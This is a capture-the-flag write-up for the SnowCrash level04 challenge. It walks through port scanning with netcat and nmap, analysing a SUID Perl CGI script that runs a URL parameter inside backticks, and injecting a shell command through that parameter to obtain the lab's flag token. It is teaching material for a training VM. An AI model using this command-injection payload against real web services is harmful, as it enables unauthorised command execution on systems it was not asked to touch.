# Abstract

```shell
level04@SnowCrash:~$ nc -zv localhost 1-10000 2>&1 | grep "succeeded"
Connection to localhost 80 port [tcp/http] succeeded!
Connection to localhost 4242 port [tcp/*] succeeded!
Connection to localhost 4646 port [tcp/*] succeeded!
Connection to localhost 4747 port [tcp/*] succeeded!
level04@SnowCrash:~$ curl http://localhost:4747/level04.pl?x="\`getflag\`"
Check flag.Here is your token : ne2searoevaevoem4ov4ar8ap
```

***

# Steps

## Initial indications

```shell
level04@SnowCrash:~$ ls -l
total 4
-rwsr-sr-x 1 flag04 level04 152 Mar  5  2016 level04.pl
```

```shell
level04@SnowCrash:~$ find / -user flag04 -print 2>/dev/null
/var/www/level04
/var/www/level04/level04.pl
/rofs/var/www/level04
/rofs/var/www/level04/level04.pl
```

When running `ls` we can find a file called `level04.pl` with SUID bit and owner _flag04_. `.pl` is the file extension for [Perl scripts](https://github.com/hennneh/snow-crash/wiki/Commands-and-Tools#phpperllua-scripting).
Opening the file shows the following code:

```shell
#!/usr/bin/perl
# localhost:4747
use CGI qw{param};
print "Content-type: text/html\n\n";
sub x {
  $y = $_[0];
  print `echo $y 2>&1`;
}
x(param("x"));
```

When executing it with `./level04.pl`, we can see the following in the terminal:

```shell
Content-type: text/html

```

If we summarize the information gained so far (Perl script, _flag04_ ownership of var/www folders, script with html and port mention and suid bit with owner _flag04_), it seems reasonable to assume that we are dealing with a web-based vulnerability here that we can exploit.

## Port scanning with netcat

We can use a simple port scanning to see if we have a chance with this approach. [[xxx]](https://www.cyberciti.biz/faq/linux-port-scanning/)

As netcat prints the port scanning output to the `stderr` file descriptor, we need to [redirect](https://github.com/hennneh/snow-crash/wiki/Commands-and-Tools#filedescriptor-redirection) it to the `stdout` one so that `grep` can filter the desired information. [[xxx]](https://unix.stackexchange.com/questions/292844/how-to-filter-the-success-message-when-using-nc-port-scan)

```shell
level04@SnowCrash:~$ nc -z -v 192.168.178.44 1-10000 2>&1 | grep "succeeded"
Connection to 192.168.178.44 80 port [tcp/http] succeeded!
Connection to 192.168.178.44 4242 port [tcp/*] succeeded!
Connection to 192.168.178.44 4646 port [tcp/*] succeeded!
Connection to 192.168.178.44 4747 port [tcp/*] succeeded!
```

Ports 80, 4242, 4646 and 4747 (which is mentioned in the perl script) are open.

If we now try to access `http://192.168.178.44`, we indeed connect to a page via the http port 80.

![image](https://user-images.githubusercontent.com/64751701/206842641-dec14fdb-1a9e-4e7b-9056-b69713f33c16.png)

If we now try this with port 4747 (`http://192.168.178.44`), a connection exists, but we just can see a blank page. The result is the same when we call the perl script. So a further script analysis is necessary, to see how it can be used.

## Script analysis

The line with `use CGI qw{param};` allows us to use parameters with perl CGI (Common Gateway Interface). Arguments can be passed with `?ARGUMENT=XXX` in the URL as query parameters. [[xxx]](https://www.cs.ait.ac.th/~on/O/oreilly/perl/learn32/ch18_04.htm), [[yxx]](https://en.wikipedia.org/wiki/URL)

Let us now analyze if and how a parameter is used in the script. `x(param("x"));` uses the CGI param() function previously loaded, so that our argument needs to be called `x` in the URL to be assigned correctly.

With that the subroutine `x` is called. [[xxx]](https://perldoc.perl.org/perlsub), [[ccc]](https://perldoc.perl.org/functions/sub)

It just assigns the first argument to the variable `y` and prints it out via a call of `echo`. Errors are [redirected](https://github.com/hennneh/snow-crash/wiki/Commands-and-Tools#filedescriptor-redirection) to the standard output.

## OS command injection

Any server-side executable code that uses client input to interact with the underlying OS might be used to inject commands to OS. [[xxx]](http://www.cs.ru.nl/E.Poll/sws2/2015/slides/sws2_3_injection.pdf)

When using shell back-ticks ``` ` ` ``` allow us to execute external commands and capture their output. This can also be used by perl. [[ccc]](https://perlmaven.com/qx#:~:text=In%20Perl%20you%20can%20use,external%20programs%20without%20capturing%20output.)

So we now only need to inject our desired command `getflag` via the argument `x` in the URL to execute this command as _flag04_. The URL then looks like ```http://192.168.178.44:4747/level04.pl?x="`getflag`"```

![image](https://user-images.githubusercontent.com/64751701/206800574-e47b6082-c7d4-4d9c-8a2b-28879c9a6367.png)

With `ne2searoevaevoem4ov4ar8ap` as the password we can move on to _level05_. 
```shell
su level05
```

***
# Sources

[1] https://www.cyberciti.biz/faq/linux-port-scanning/

[2] https://unix.stackexchange.com/questions/292844/how-to-filter-the-success-message-when-using-nc-port-scan

[3] https://www.cs.ait.ac.th/~on/O/oreilly/perl/learn32/ch18_04.htm

[4] https://en.wikipedia.org/wiki/URL

[5] https://perldoc.perl.org/perlsub

[6] http://www.cs.ru.nl/E.Poll/sws2/2015/slides/sws2_3_injection.pdf

[7] https://perlmaven.com/qx#:~:text=In%20Perl%20you%20can%20use,external%20programs%20without%20capturing%20output.

***

# Appendix

## Port scanning with nmap

https://www.cyberciti.biz/networking/nmap-command-examples-tutorials/

nmap does not exist on this machine, but we can run it from the outside and scan all the ports

```shell
henne@DESKTOP-41RB20U:~$ sudo nmap -p- -sV -O 192.168.178.56
[sudo] password for henne:
Starting Nmap 7.80 ( https://nmap.org ) at 2022-11-30 11:21 CET
Nmap scan report for 192.168.178.56
Host is up (0.00047s latency).
Not shown: 65531 closed ports
PORT     STATE SERVICE VERSION
80/tcp   open  http    Apache httpd 2.2.22 ((Ubuntu))
4242/tcp open  ssh     OpenSSH 5.9p1 Debian 5ubuntu1.7 (Ubuntu Linux; protocol 2.0)
4646/tcp open  http    Apache httpd 2.2.22 ((Ubuntu))
4747/tcp open  http    Apache httpd 2.2.22 ((Ubuntu))
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.80%E=4%D=11/30%OT=80%CT=1%CU=40784%PV=Y%DS=2%DC=I%G=Y%TM=63872E
OS:E5%P=x86_64-pc-linux-gnu)SEQ(SP=105%GCD=1%ISR=10D%TI=Z%CI=I%II=I%TS=8)OP
OS:S(O1=M5B4ST11NW4%O2=M5B4ST11NW4%O3=M5B4NNT11NW4%O4=M5B4ST11NW4%O5=M5B4ST
OS:11NW4%O6=M5B4ST11)WIN(W1=3890%W2=3890%W3=3890%W4=3890%W5=3890%W6=3890)EC
OS:N(R=Y%DF=Y%T=40%W=3908%O=M5B4NNSNW4%CC=Y%Q=)T1(R=Y%DF=Y%T=40%S=O%A=S+%F=
OS:AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)T5(
OS:R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)T6(R=Y%DF=Y%T=40%W=0%S=A%A=Z%
OS:F=R%O=%RD=0%Q=)T7(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)U1(R=Y%DF=N
OS:%T=40%IPL=164%UN=0%RIPL=G%RID=G%RIPCK=G%RUCK=46FC%RUD=G)IE(R=Y%DFI=N%T=4
OS:0%CD=S)
Network Distance: 2 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 43.03 seconds
```

https://nmap.org/nsedoc/scripts/http-shellshock.html
```shell
~$ nmap 192.168.178.44 -p- --script=http-shellshock         
Starting Nmap 7.80 ( https://nmap.org ) at 2022-12-10 09:40 CET
Nmap scan report for 192.168.178.44
Host is up (0.013s latency).
Not shown: 65531 closed ports
PORT     STATE SERVICE
80/tcp   open  http
4242/tcp open  vrml-multi-use
4646/tcp open  unknown
4747/tcp open  buschtrommel

Nmap done: 1 IP address (1 host up) scanned in 23.86 seconds
```

## Others

CGI not working with POST -> https://stackoverflow.com/questions/2298787/passing-cgi-parameters-to-a-form-via-an-url
